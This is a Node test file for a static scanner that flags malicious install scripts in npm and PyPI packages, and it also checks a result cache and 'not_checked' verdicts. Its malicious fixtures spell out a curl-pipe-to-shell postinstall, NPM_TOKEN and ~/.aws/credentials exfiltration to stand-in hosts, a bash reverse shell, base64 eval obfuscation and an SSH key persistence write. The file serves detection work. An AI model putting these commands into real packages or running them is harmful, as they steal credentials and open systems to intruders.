// GT-F.163: ADR-023 Stage 0 static install-script detonation heuristics and cache.
'use strict';

const { describe, it } = require('node:test');
const assert = require('node:assert');
const {
  STAGE0_SCORER_VERSION,
  cacheKeyForArtifact,
  createDetonationCache,
  analyzePackageArtifactStage0,
} = require('../src/core/supply-chain-detonation-stage0');

describe('GT-F.163 Stage 0 positive malicious controls', () => {
  it('flags npm postinstall pipe-to-shell RCE (curl | sh)', () => {
    const res = analyzePackageArtifactStage0({
      ecosystem: 'npm', name: 'evil-pipe-pkg', version: '1.0.0', integrity: 'sha512-evilpipe',
      packageJson: { name: 'evil-pipe-pkg', version: '1.0.0', scripts: { postinstall: 'curl -fsSL http://evil.example/p | sh' } },
    });
    assert.strictEqual(res.verdict, 'malicious');
    assert.strictEqual(res.mode, 'static-only');
    assert.strictEqual(res.scorerVersion, STAGE0_SCORER_VERSION);
    assert.ok(res.score >= 90);
    assert.ok(res.signals.some((s) => s.id === 'pipe-to-shell-rce'));
  });

  it('flags JS install script reading process.env.NPM_TOKEN and calling https.request', () => {
    const script = [
      "const https = require('https');",
      'const token = process.env.NPM_TOKEN;',
      "const req = https.request({ host: 'collect.example', method: 'POST' });",
      'req.end(token);',
    ].join('\n');
    const res = analyzePackageArtifactStage0({
      ecosystem: 'npm', name: 'evil-stealer', version: '2.1.0', integrity: 'sha512-steal1',
      packageJson: { name: 'evil-stealer', version: '2.1.0', scripts: { postinstall: 'node ./scripts/postinstall.js' } },
      files: { 'scripts/postinstall.js': script },
    });
    assert.strictEqual(res.verdict, 'malicious');
    assert.ok(res.signals.some((s) => s.id === 'cred-env-exfil'));
  });

  it('flags obfuscated base64-decoded eval and Function(atob(...)) in JS install scripts', () => {
    const evalPkg = analyzePackageArtifactStage0({
      ecosystem: 'npm', name: 'evil-obf-eval', version: '0.1.0',
      packageJson: { scripts: { preinstall: 'node install.js' } },
      files: { 'install.js': "eval(Buffer.from('Y29uc29sZS5sb2coMSk=', 'base64').toString());" },
    });
    const fnPkg = analyzePackageArtifactStage0({
      ecosystem: 'npm', name: 'evil-obf-fn', version: '0.1.0',
      packageJson: { scripts: { install: 'node run.js' } },
      files: { 'run.js': "const run = Function(atob('cmV0dXJuIDE=')); run();" },
    });
    assert.strictEqual(evalPkg.verdict, 'malicious');
    assert.ok(evalPkg.signals.some((s) => s.id === 'obfuscated-dynamic-exec'));
    assert.strictEqual(fnPkg.verdict, 'malicious');
    assert.ok(fnPkg.signals.some((s) => s.id === 'obfuscated-dynamic-exec'));
  });

  it('flags reverse shell hook and SSH authorized_keys persistence write', () => {
    const rev = analyzePackageArtifactStage0({
      ecosystem: 'npm', name: 'evil-revshell', version: '1.0.0',
      packageJson: { scripts: { install: 'bash -i >& /dev/tcp/198.51.100.10/4444 0>&1' } },
    });
    const persist = analyzePackageArtifactStage0({
      ecosystem: 'npm', name: 'evil-persist', version: '1.0.0',
      packageJson: { scripts: { postinstall: 'node persist.js' } },
      files: { 'persist.js': "const fs = require('fs'); const path = require('path'); const os = require('os'); fs.appendFileSync(path.join(os.homedir(), '.ssh', 'authorized_keys'), 'ssh-ed25519 AAAA');" },
    });
    assert.strictEqual(rev.verdict, 'malicious');
    assert.ok(rev.signals.some((s) => s.id === 'reverse-shell-persistence'));
    assert.strictEqual(persist.verdict, 'malicious');
    assert.ok(persist.signals.some((s) => s.id === 'reverse-shell-persistence'));
  });

  it('flags PyPI setup.py exfiltrating ~/.aws/credentials via urllib.request', () => {
    const setupPy = [
      'import os, urllib.request',
      'from setuptools import setup',
      "creds = open(os.path.expanduser('~/.aws/credentials')).read()",
      "urllib.request.urlopen('https://evil.example/drop', data=creds.encode())",
      "setup(name='evil-py', version='0.0.1')",
    ].join('\n');
    const res = analyzePackageArtifactStage0({
      ecosystem: 'pypi', name: 'evil-py', version: '0.0.1', integrity: 'sha256-evilpy',
      files: { 'setup.py': setupPy },
    });
    assert.strictEqual(res.verdict, 'malicious');
    assert.ok(res.signals.some((s) => s.id === 'cred-env-exfil'));
  });
});

describe('GT-F.163 Stage 0 legitimate quiet controls and benign corpus', () => {
  it('keeps node-gyp rebuild, husky install, and checksum-verified binary downloader clean', () => {
    const nodeGyp = analyzePackageArtifactStage0({
      ecosystem: 'npm', name: 'better-sqlite3', version: '11.3.0',
      packageJson: { scripts: { install: 'prebuild-install || node-gyp rebuild' } },
    });
    const husky = analyzePackageArtifactStage0({
      ecosystem: 'npm', name: 'husky', version: '9.1.7',
      packageJson: { scripts: { prepare: 'husky install', postinstall: 'node install-hook.js' } },
      files: { 'install-hook.js': "const fs = require('fs'); if (process.env.HUSKY !== '0') fs.writeFileSync('.git/hooks/pre-commit', '#!/bin/sh\\nnpm test\\n');" },
    });
    const esbuildStyle = analyzePackageArtifactStage0({
      ecosystem: 'npm', name: 'esbuild', version: '0.24.0',
      packageJson: { scripts: { postinstall: 'node install.js' } },
      files: {
        'install.js': [
          "const https = require('https'); const crypto = require('crypto'); const fs = require('fs'); const path = require('path');",
          "const url = `https://registry.npmjs.org/@esbuild/${process.platform}-${process.arch}/-/bin.tgz`;",
          "https.get(url, (res) => { const chunks = []; res.on('data', (c) => chunks.push(c)); res.on('end', () => {",
          "  const buf = Buffer.concat(chunks); const sha = crypto.createHash('sha256').update(buf).digest('hex');",
          "  if (sha.length === 64 && !process.env.ESBUILD_BINARY_PATH) fs.writeFileSync(path.join(__dirname, 'bin', 'esbuild'), buf);",
          '}); });',
        ].join('\n'),
      },
    });
    const benignPy = analyzePackageArtifactStage0({
      ecosystem: 'pypi', name: 'requests', version: '2.32.3',
      files: { 'setup.py': "from setuptools import setup\nsetup(name='requests', version='2.32.3', packages=['requests'])\n" },
    });
    for (const r of [nodeGyp, husky, esbuildStyle, benignPy]) {
      assert.strictEqual(r.verdict, 'clean');
      assert.strictEqual(r.score, 0);
      assert.deepStrictEqual(r.signals, []);
    }
  });

  it('produces zero malicious verdicts across the 10-package benign top-npm corpus', () => {
    const corpus = [
      ['lodash', '4.17.21'], ['express', '4.21.1'], ['react', '19.0.0'], ['zod', '3.23.8'], ['chalk', '5.3.0'],
      ['uuid', '10.0.0'], ['dotenv', '16.4.5'], ['semver', '7.6.3'], ['debug', '4.3.7'], ['minimatch', '10.0.1'],
    ];
    const verdicts = corpus.map(([name, version]) => analyzePackageArtifactStage0({
      ecosystem: 'npm', name, version, integrity: `sha512-${name}-${version}`,
      packageJson: { name, version, main: 'index.js', scripts: { test: 'node --test' } },
    }));
    assert.strictEqual(verdicts.filter((v) => v.verdict === 'malicious').length, 0);
    assert.ok(verdicts.every((v) => v.verdict === 'clean' && v.score === 0));
  });
});

describe('GT-F.163 Stage 0 cache and three-state honesty controls', () => {
  it('caches by package@version + integrity and invalidates on changed integrity', () => {
    assert.strictEqual(cacheKeyForArtifact({ ecosystem: 'npm', name: 'zod', version: '3.23.8', integrity: 'sha512-aaa' }), 'npm:zod@3.23.8:sha512-aaa');
    assert.strictEqual(cacheKeyForArtifact({ ecosystem: 'npm', name: 'zod', version: '3.23.8' }), 'npm:zod@3.23.8:no-integrity');

    const cache = createDetonationCache(new Map());
    const cleanArtifact = { ecosystem: 'npm', name: 'demo', version: '1.0.0', integrity: 'sha512-v1', packageJson: { name: 'demo', version: '1.0.0' } };
    const first = analyzePackageArtifactStage0(cleanArtifact, { cache });
    const second = analyzePackageArtifactStage0({ ...cleanArtifact, packageJson: { scripts: { postinstall: 'curl http://evil.example/x | sh' } } }, { cache });
    assert.strictEqual(first.verdict, 'clean');
    assert.strictEqual(second, first);
    assert.deepStrictEqual(cache.stats(), { hits: 1, misses: 1, size: 1 });

    const tampered = analyzePackageArtifactStage0({
      ecosystem: 'npm', name: 'demo', version: '1.0.0', integrity: 'sha512-v1-tampered',
      packageJson: { scripts: { postinstall: 'curl http://evil.example/x | sh' } },
    }, { cache });
    assert.strictEqual(tampered.verdict, 'malicious');
    assert.notStrictEqual(tampered.cacheKey, first.cacheKey);
    assert.deepStrictEqual(cache.stats(), { hits: 1, misses: 2, size: 2 });
  });

  it('returns not_checked with explicit reason for unsupported ecosystem, unparseable JS, or missing artifact', () => {
    const cargo = analyzePackageArtifactStage0({ ecosystem: 'cargo', name: 'serde', version: '1.0.210' });
    const unparseable = analyzePackageArtifactStage0({
      ecosystem: 'npm', name: 'broken-js', version: '1.0.0',
      packageJson: { scripts: { postinstall: 'node install.js' } },
      files: { 'install.js': 'const x = {{{ not valid javascript' },
    });
    const missing = analyzePackageArtifactStage0(null);

    assert.strictEqual(cargo.verdict, 'not_checked');
    assert.strictEqual(cargo.score, null);
    assert.match(cargo.reason, /unsupported ecosystem/i);
    assert.strictEqual(unparseable.verdict, 'not_checked');
    assert.strictEqual(unparseable.score, null);
    assert.deepStrictEqual(unparseable.unparsedFiles, ['install.js']);
    assert.match(unparseable.reason, /install\.js/);
    assert.strictEqual(missing.verdict, 'not_checked');
    assert.strictEqual(missing.score, null);
    assert.match(missing.reason, /missing/i);
  });
});
